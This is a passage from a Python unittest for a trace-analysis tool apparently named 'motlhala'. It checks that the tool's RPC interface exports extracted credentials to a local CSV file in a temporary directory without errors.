            self.assertIn("Credentials", ep_md_txt)

            # RPC export_extract(scope="credentials")
            with subprocess.Popen(
                [sys.executable, "-B", "-m", "motlhala", "trace", "--db", db_p, "--_rpc"],
                stdin=subprocess.PIPE, stdout=subprocess.PIPE, stderr=subprocess.PIPE,
                text=True, env=env,
            ) as rpc_proc:
                assert rpc_proc.stdin is not None and rpc_proc.stdout is not None
                rpc_out = os.path.join(tmp, "rpc_creds.csv")
                req = json.dumps({"id": 1, "method": "export_extract", "params": {"scope": "credentials", "format": "csv", "path": rpc_out}})
                rpc_proc.stdin.write(req + "\n")
                rpc_proc.stdin.flush()
                resp = json.loads(rpc_proc.stdout.readline())
                rpc_proc.stdin.close()
                rpc_proc.wait(timeout=5)
            self.assertNotIn("error", resp, resp)
            self.assertEqual(resp["result"]["scope"], "credentials")
            self.assertTrue(os.path.exists(rpc_out))


if __name__ == "__main__":
    unittest.main()
